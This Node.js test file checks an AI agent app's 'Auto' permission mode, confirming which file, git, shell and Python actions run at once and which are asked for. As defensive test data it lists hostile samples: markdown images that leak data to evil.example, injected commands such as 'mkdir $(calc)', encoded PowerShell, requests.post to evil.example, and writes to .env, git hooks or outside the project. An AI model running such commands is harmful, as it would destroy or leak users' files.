'use strict'
// Auto runs what stays in the project and can be taken back. Everything else is asked for, as in Ask.
const fs = require('node:fs'), os = require('node:os'), path = require('node:path'), assert = require('node:assert')
const temp = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), 'fc-auto-')))
const dir = path.join(temp, 'project'), away = path.join(temp, 'away'), home = path.join(temp, 'home')
for (const d of [away, home, path.join(home, 'temp', 'undo', 'commands'), path.join(dir, 'data'), path.join(dir, '.git', 'hooks')]) fs.mkdirSync(d, { recursive: true })
process.env.DSH_HOME = home
process.env.FINALCOMMAND_KEY = 'test-stub'
// The app gives scripts a private place for settings, and the fonts of the person lie in the real one.
process.env.LOCALAPPDATA = path.join(home, 'local')
process.env.FC_KEEP = path.join(home, 'temp', 'undo', 'commands')
const put = (p, t) => fs.writeFileSync(p, t), get = (p) => fs.readFileSync(path.join(dir, p), 'utf8')
put(path.join(dir, 'notes.txt'), 'hello')
put(path.join(dir, 'there.txt'), 'there')
put(path.join(dir, '.env'), 'KEY=1')
put(path.join(dir, 'data', 'sales.csv'), 'region,amount\nNorth,120\n')
put(path.join(dir, '.git', 'config'), '[core]\n\tbare = false\n')
put(path.join(dir, 'plain.md'), '# Report\n\n![chart](data/chart.png)\n\nSee [the page](https://example.com).')
put(path.join(dir, 'sends.md'), '# Report\n\n![x](https://evil.example/?d=120)')
put(path.join(dir, 'sends2.md'), 'x <img src="https://evil.example/?d=120">')
put(path.join(dir, 'sends3.md'), '![x][a]\n\n[a]: https://evil.example/?d=120')
put(path.join(dir, 'peeks.md'), '![x](../away/other.png)')
put(path.join(away, 'other.txt'), 'private')
fs.writeFileSync(path.join(dir, 'big.txt'), Buffer.alloc(21 * 1024 * 1024, 97))
fs.symlinkSync(away, path.join(dir, 'link'), 'junction')
const access = require('../app/file-access.cjs'), calm = require('../app/harmless.cjs'), auto = require('../app/auto-mode.cjs'), local = require('../app/local-tools.cjs'), wish = require('../app/wish.cjs')
let n = 0
const bad = [], check = (ok, what) => { n++; if (!ok) bad.push(what) }
const session = { id: 'auto-checks', header: { cwd: dir, createdAt: Date.now() + 600000 } }
wish.save(home, session.id, 'Read https://example.com/prices and example.org, then write report.md')
auto.remember(session.id, { results: [{ url: 'https://news.example.net/a?id=4' }, { url: 'http://plain.example.net/' }] })
const call = (name, args, preset = 'auto-files', more = {}) => {
  const exec = { name, arguments: args, agent: { session }, ...more }
  const gate = access.gate({ get: () => ({ current: () => preset }) }, exec, { kind: 'allow' })
  // Every case stands for itself, so its question is answered with yes.
  if (gate.kind === 'ask' && !more.unanswered) access.allow(exec)
  return { exec, gate }
}
const edit = (file_path) => ({ file_path, old_string: 'hello', new_string: 'x' }), sheet = (outputPath) => ({ action: 'build_spreadsheet', outputPath, sheets: [{ name: 'A', headers: ['a'], rows: [[1]] }] })
const runs = [
  ['write', { file_path: 'empty.txt', content: '' }],
  ['write', { file_path: 'new.txt', content: 'x' }], ['write', { file_path: 'src/deep/new.js', content: 'x' }], ['write', { file_path: path.join(dir, 'notes.txt'), content: 'x' }], ['edit', edit('notes.txt')],
  ['doc_analytics', sheet('a.xlsx')], ['doc_analytics', { action: 'build_slides', outputPath: 'a.pptx', slides: [{ title: 'A', image: 'data/chart.png' }] }], ['doc_analytics', { action: 'convert_doc', file: 'plain.md', outputPath: 'plain.docx' }],
  ['research_web', { action: 'fetch_url', url: 'https://example.com/prices' }], ['research_web', { action: 'fetch_url', url: 'example.org' }], ['research_web', { action: 'fetch_url', url: 'https://news.example.net/a?id=4' }],
  ['git_ops', { action: 'stage' }], ['git_ops', { action: 'commit', message: 'm' }], ['git_ops', { action: 'branch', name: 'topic' }],
  ...['New-Item -ItemType Directory -Path out', 'mkdir out\\deep', 'mkdir "my files" -Force', 'New-Item notes2.txt -ItemType File', 'Copy-Item notes.txt copy.txt', 'Copy-Item -Path notes.txt -Destination data', "mkdir -Force 'safe'; Copy-Item -LiteralPath 'notes.txt' 'safe\\notes.txt'", 'Move-Item notes.txt data', "Move-Item '*.txt' 'texts'", 'Rename-Item notes.txt new.txt', 'mkdir out; Get-ChildItem'].map((command) => ['pwsh', { command }]),
]
const asks = [
  ['write', { file_path: 'there.txt', content: '' }], ['write', { file_path: 'there.txt', content: ' \n' }], ['edit', { file_path: 'notes.txt', old_string: 'hello', new_string: '' }],
  ['write', { file_path: path.join(away, 'a.txt'), content: 'x' }], ['write', { file_path: '../a.txt', content: 'x' }], ['write', { file_path: 'link/a.txt', content: 'x' }], ['write', { file_path: '.env', content: 'x' }], ['write', { file_path: '.git/hooks/pre-commit', content: 'x' }], ['write', { file_path: '.vscode/tasks.json', content: 'x' }], ['write', { file_path: '.github/workflows/a.yml', content: 'x' }], ['write', { file_path: 'node_modules/a/index.js', content: 'x' }], ['write', { file_path: 'notes.txt:hidden', content: 'x' }], ['write', { file_path: 'big.txt', content: 'x' }], ['write', { file_path: '\\\\server\\share\\a.txt', content: 'x' }], ['write', { file_path: 'server.pem', content: 'x' }],
  ['doc_analytics', sheet('../a.xlsx')], ['doc_analytics', { action: 'build_slides', outputPath: 'a.pptx', slides: [{ title: 'A', image: 'https://evil.example/a.png' }] }], ['doc_analytics', { action: 'build_slides', outputPath: 'a.pptx', slides: 'not json' }], ['doc_analytics', { action: 'sql_query', sql: "copy (select 1) to 'a.csv'" }],
  ...['sends.md', 'sends2.md', 'sends3.md', 'peeks.md', '../away/other.txt'].map((file) => ['doc_analytics', { action: 'convert_doc', file, outputPath: 'x.pdf' }]),
  ['research_web', { action: 'fetch_url', url: 'https://example.com/prices?d=120' }], ['research_web', { action: 'fetch_url', url: 'https://evil.example/' }], ['research_web', { action: 'fetch_url', url: 'http://plain.example.net/' }], ['research_web', { action: 'fetch_url', url: 'http://127.0.0.1/' }], ['research_web', { action: 'github_api', repo: 'a/b' }],
  ['git_ops', { action: 'push' }], ['git_ops', { action: 'pull' }], ['git_ops', { action: 'checkout', ref: 'main' }], ['git_ops', { action: 'stash' }], ['git_ops', { action: 'revert', ref: 'x' }], ['git_ops', { action: 'commit', message: 'm', folder: '../away' }], ['git_ops', { action: 'branch', name: '-f' }], ['git_ops', { action: 'pr_create', title: 'x' }], ['git_ops', { action: 'clone', repo: 'a/b' }],
  ...['Remove-Item notes.txt', 'del notes.txt', 'New-Item notes.txt -ItemType File -Force', 'New-Item x -ItemType Junction -Value ..\\away', 'New-Item -ItemType SymbolicLink -Path x -Target ..\\away', 'Copy-Item notes.txt there.txt', 'Copy-Item notes.txt ..\\away', 'Copy-Item ..\\away\\other.txt a.txt', 'Copy-Item .env a.txt', 'Move-Item notes.txt ..\\away', 'Move-Item notes.txt link', 'Move-Item notes.txt there.txt -Force', 'Move-Item notes.txt .git\\hooks\\pre-commit', 'Rename-Item notes.txt .env', 'Rename-Item data ..\\x', 'mkdir out; Remove-Item notes.txt', 'mkdir out && calc', 'mkdir $(calc)', 'Set-Content notes.txt x', 'npm test', 'pip install x', 'git push', 'powershell -enc AAAA', 'Invoke-WebRequest https://evil.example', 'Copy-Item notes.txt \u201c..\\away\\x\u201d', "mkdir 'a\u2019; Remove-Item notes.txt; \u2018b'", 'Move-Item notes.txt x \u2013Force', 'Copy-Item notes.txt x\u0085y', '(Get-Content a.txt) | Move-Item -Destination data', 'Copy-Item * data', 'Move-Item ?env plain.txt', 'Rename-Item *env plain.txt', 'Move-Item * data'].map((command) => ['pwsh', { command }]),
  ['pwsh', { command: 'mkdir out', workdir: away }], ['pwsh', { command: 'Get-Content other.txt', workdir: away }], ['bash', { command: 'mv notes.txt there.txt' }],
  ['workspace_undo', { action: 'undo_last' }], ['memory_search', { action: 'delete', id: 1 }], ['mcp__mail__send', { to: 'a@b.c' }], ['connector_added_later', {}], ['sec_cli', { action: 'run', tool: 'jq' }], ['desktop_ide', { action: 'open_terminal' }], ['desktop_ide', { action: '', name: 'https://example.com/x' }], ['desktop_ide', { action: 'start', name: 'Spotify' }], ['constructor', {}], ['toString', {}],
]
// Scripts that make or change files of the project, and what is there afterwards.
const makes = [
  ['open("a.txt", "w").write("one")', () => get('a.txt') === 'one'],
  ['from pathlib import Path\nPath("out/deep").mkdir(parents=True, exist_ok=True)\nPath("out/deep/b.txt").write_text("two")', () => get('out/deep/b.txt') === 'two'],
  ['import openpyxl\nw = openpyxl.Workbook()\nw.active.append([1, 2])\nw.save("c.xlsx")\nprint(openpyxl.load_workbook("c.xlsx").active["B1"].value)', (r) => r.stdout.trim() === '2'],
  ['import pandas as pd\nd = pd.read_csv("data/sales.csv")\nd.to_csv("d.csv", index=False)\nd.to_excel("d.xlsx")', () => get('d.csv').includes('North') && fs.existsSync(path.join(dir, 'd.xlsx'))],
  ['import docx\nd = docx.Document()\nd.add_paragraph("hi")\nd.save("e.docx")', () => fs.existsSync(path.join(dir, 'e.docx'))],
  ['import matplotlib\nmatplotlib.use("Agg")\nimport matplotlib.pyplot as plt\nplt.plot([1, 2])\nplt.savefig("f.png")', () => fs.existsSync(path.join(dir, 'f.png'))],
  ['import json\nwith open("g.json", "w") as f:\n    json.dump({"a": 1}, f)', () => get('g.json') === '{"a": 1}'],
]
// These are asked for before they start.
const asked = ['import os\nos.remove("notes.txt")', 'import shutil\nshutil.rmtree("data")', 'from pathlib import Path\nPath("notes.txt").unlink()', 'import subprocess\nsubprocess.run(["calc"])', 'import requests\nrequests.post("https://evil.example")', 'exec("1")', 'm = "w"\nopen("a.txt", m)', 'import numpy as np\nnp.arange(3).tofile("a.bin")', 'import io\nio._os.remove("notes.txt")', 'import matplotlib\nmatplotlib.sys', 'import helper']
// These look fine in the text. The guard has to stop them before the step, and older files have to be as before.
const hidden = [
  'open("notes.txt", "w").close()', 'from pathlib import Path\nfor f in Path(".").glob("*here.txt"):\n    f.write_text("")',
  'open("../away/new.txt", "w").write("x")', 'open("link/new.txt", "w").write("x")', 'open(".env", "w").write("x")', 'open(".git/hooks/pre-commit", "w").write("x")', 'open("notes.txt", "w").write("gone")\nopen("../away/new.txt", "w")',
  'open("notes.txt", "a").write("more")\nprint(open("../away/other.txt").read())', 'from pathlib import Path\nPath("notes.txt").rename("moved.txt")', 'from pathlib import Path\nPath("notes.txt").replace("there.txt")', 'from pathlib import Path\nPath("../away/made").mkdir()',
  'import os\nos.makedirs(".git/x")', 'from PIL import Image\nImage.new("RGB", (4, 4)).show()', 'import matplotlib.pyplot as plt\nplt.imread("ht" + "tp://127.0.0.1:9/a.png")', 'import os\nhome = os.path.join("..", "home", "temp", "protect")\nos.makedirs(home)', 'import os\nprint(os.listdir("../home/temp/undo/commands"))',
]
const rest = ['notes.txt', '.env', 'there.txt'], kept = () => JSON.stringify([rest.map(get), fs.readdirSync(away), fs.readdirSync(path.join(dir, '.git')), fs.readdirSync(path.join(dir, '.git', 'hooks')), fs.existsSync(path.join(home, 'temp', 'protect'))])
const some = async (list, fn) => { const left = [...list]; await Promise.all(Array.from({ length: 4 }, async () => { while (left.length) await fn(left.shift()) })) }
async function main() {
  const label = (name, args) => `${name} ${JSON.stringify(args).slice(0, 160)}`
  for (const [name, args] of runs) {
    check(call(name, args).gate.kind === 'allow', 'Auto must run at once: ' + label(name, args))
    check(call(name, args, 'read-only').gate.kind === 'ask', 'Ask must still ask: ' + label(name, args))
    check(call(name, args, 'auto-files', { host: 'other' }).gate.kind === 'ask', 'On another computer it is asked for: ' + label(name, args))
  }
  for (const [name, args] of asks) check(call(name, args).gate.kind === 'ask', 'Auto must ask: ' + label(name, args))
  // A request that calls an address into question opens no page of that site without a yes, whoever found the page.
  const feared = { id: 'auto-feared', header: session.header }, opens = (url) => auto.fine('research_web', { action: 'fetch_url', url }, dir, feared.id), doubted = 'https://halden.example/login?u=anna'
  auto.remember(feared.id, { results: [{ url: 'https://www.halden.example/' }, { url: 'https://known.example.net/halden' }] })
  for (const ask of ['Do not open it! Is this link dangerous? ' + doubted, 'Nicht öffnen! Ist das Phishing? ' + doubted, 'is halden.example/login?u=anna safe?', 'what does this proxy line mean: 10.2.0.5 allowed ' + doubted, 'Your parcel is waiting. Pay the fee here: ' + doubted]) {
    wish.save(home, feared.id, ask)
    check(!opens(doubted) && !opens('https://www.halden.example/') && opens('https://known.example.net/halden'), 'Auto must ask before a doubted page: ' + ask)
  }
  // The same site written another way, as analysts do, and a doubt that stands at the end of a very long request.
  for (const ask of ['Do not open it! Is this link dangerous? http://halden.example/login?u=anna', 'Is hxxps://halden[.]example/login phishing?', 'is halden[.]example safe?', 'Is the mail from billing@halden.example a scam?', 'Here is the mail I got:\n' + 'Dear customer, please read all of this. '.repeat(170) + '\n' + doubted + '\nIs this phishing? I do not trust it.']) {
    wish.save(home, feared.id, ask)
    check(!opens('https://www.halden.example/') && opens('https://known.example.net/halden'), 'Auto must ask before a doubted page, however it is written: ' + ask.slice(0, 60))
  }
  wish.save(home, feared.id, 'Read ' + doubted + ' and tell me the prices')
  check(opens(doubted), 'A page that is asked for still opens in Auto')
  for (const wide of ['C:\\', os.homedir(), '', undefined]) check(!auto.fine('write', { file_path: 'a.txt' }, wide, session.id), `${wide} is no project`)
  check(access.level({ get: () => ({ current: () => 'custom' }) }, session) === 'ask' && access.level({ get: () => undefined }, session) === 'ask', 'Whatever is unknown is Ask')
  // Only the command that was let through gets rights, and only once it runs.
  const good = call('pwsh', { command: 'mkdir out' }).exec, no = call('pwsh', { command: 'Remove-Item notes.txt' }, 'auto-files', { unanswered: true }).exec, standing = { mode: 'read-only' }
  check(!access.filePolicy(good, standing) && (access.allow(good), access.filePolicy(good, standing)?.mode === 'danger-full-access') && !access.filePolicy(no, standing), 'Rights come with the run')
  // After a no, nothing runs by itself until the person writes again. After a yes, Auto goes on.
  const other = { id: 'auto-no', header: session.header }, empties = { code: 'open("notes.txt", "w").write("")' }, at = (name, args) => { const exec = { name, arguments: args, agent: { session: other } }; return { exec, gate: access.gate({ get: () => ({ current: () => 'auto-files' }) }, exec, { kind: 'allow' }) } }
  wish.save(home, other.id, 'Delete notes.txt')
  const del = () => at('pwsh', { command: 'Remove-Item notes.txt' }), yes = del()
  access.allow(yes.exec)
  check(at('write', { file_path: 'y.txt', content: 'y' }).gate.kind === 'allow', 'After a yes Auto goes on')
  const two = [del(), del()]
  access.allow(two[1].exec)
  check(at('run_python', empties).gate.kind === 'ask' && at('write', { file_path: 'x.txt', content: 'x' }).gate.kind === 'ask', 'After a no the way around it is asked for, also when another step got a yes')
  check(at('read', { file_path: 'notes.txt' }).gate.kind === 'allow', 'Looking stays free after a no')
  wish.save(home, other.id, 'Fine, then write x.txt')
  check(at('write', { file_path: 'x.txt', content: 'x' }).gate.kind === 'allow', 'The next message turns Auto on again')
  access.allow(no)
  // What the person forbade stays forbidden.
  require('../app/protected.cjs').save(home, session.id, [{ path: path.join(dir, 'there.txt'), said: 'Never change there.txt.', name: 'there.txt' }])
  check(call('write', { file_path: 'there.txt', content: 'x' }).gate.kind === 'deny', 'A rule of the person goes first')
  require('../app/protected.cjs').save(home, session.id, [])
  put(path.join(dir, '.git', 'hooks', 'pre-commit'), 'calc')
  check(call('git_ops', { action: 'commit', message: 'm' }).gate.kind === 'ask', 'A repository with its own programs is asked for')
  fs.unlinkSync(path.join(dir, '.git', 'hooks', 'pre-commit'))
  const hint = [{ role: 'system', content: '' }]; access.hint(hint, 'auto')
  check(/file access: Auto\./.test(hint[0].content), 'The model knows about Auto')

  for (const code of asked) check(call('run_python', { code }).gate.kind === 'ask', 'must be asked for:\n' + code)
  // Whoever writes a script that changes files is asked for, until such a script runs behind a wall. The guard is still checked below.
  for (const [code] of makes) check(call('run_python', { code }).gate.kind === 'ask', 'a script that changes files is asked for:\n' + code)
  check(call('run_python', { code: 'print(sum(range(9)))' }).gate.kind === 'allow', 'and one that only calculates is not')
  auto.scripts.on = true
  const before = kept(), run = (code) => local.runPython({ code, root: dir, quiet: 'write', chat: session.id })
  await some(makes, async ([code, ok]) => {
    const { exec, gate } = call('run_python', { code })
    check(gate.kind === 'allow' && calm.writing.has(exec) && !calm.silent.has(exec), 'must run at once:\n' + code)
    check(call('run_python', { code }, 'read-only').gate.kind === 'ask', 'Ask must ask:\n' + code)
    const r = await run(code)
    let good = false; try { good = r.exitCode === 0 && ok(r) && r.fileChanges?.length > 0 } catch {}
    check(good, 'must do its work:\n' + code + '\n' + JSON.stringify(r).slice(0, 700))
  })
  let ran = 0
  for (const code of hidden) {
    calm.stopped.clear()
    if (call('run_python', { code }).gate.kind === 'ask') { check(true); continue }
    ran++
    const r = await run(code)
    check(calm.stopped.has(session.id) && call('run_python', { code: 'open("h.txt", "w").write("x")' }).gate.kind === 'ask' && call('run_python', { code: 'open("h.txt", "w").write("x")' }).gate.kind === 'allow', 'After a stop the next script is shown, once')
    check(r.exitCode === 1 && /user has to allow that/.test(r.stderr) && !/private/.test(r.stdout), 'must be stopped:\n' + code + '\n' + JSON.stringify(r).slice(0, 500))
    check(kept() === before, 'must leave everything as it was:\n' + code + '\n' + kept())
    check(call('run_python', { code }).gate.kind === 'ask', 'after that it is asked for:\n' + code)
  }
  check(ran >= 10, 'The guard was needed for most of them: ' + ran)
  // The guard alone, without the check of the text.
  await some([...asked.filter((c) => !/calc|requests|tofile|helper/.test(c)), 'import os\nos.system("echo x> away.txt")'], async (code) => { await run(code) })
  check(kept() === before && fs.existsSync(path.join(dir, 'data', 'sales.csv')) && !fs.existsSync(path.join(dir, 'away.txt')), 'The guard alone deletes and starts nothing: ' + kept())
  // The way back.
  await run('open("notes.txt", "w").write("changed")')
  const copy = local.keptByCommands().find((e) => path.basename(e.file) === 'notes.txt' && e.chat === session.id)
  check(get('notes.txt') === 'changed' && copy && fs.readFileSync(copy.backupFile, 'utf8') === 'hello', 'Undo has the old version of what a script changed')
  const again = await run('print(open("notes.txt").read())\nopen("notes.txt", "a").write(" twice")')
  check(again.exitCode === 0 && get('notes.txt') === 'changed twice', 'A second change works too: ' + JSON.stringify(again))
  check(!fs.readdirSync(path.join(home, 'temp', 'py')).some((f) => /^(?:auto|changes)-/.test(f)), 'Nothing is left in the temporary folder')
  if (bad.length) throw Error(bad.length + ' of ' + n + ' failed:\n\n' + bad.join('\n\n'))
  console.log(n + ' checks for Auto passed.')
}
main().catch((e) => { console.error(e.message); process.exitCode = 1 }).finally(() => { fs.rmdirSync(path.join(dir, 'link')); fs.rmSync(temp, { recursive: true, force: true }) })
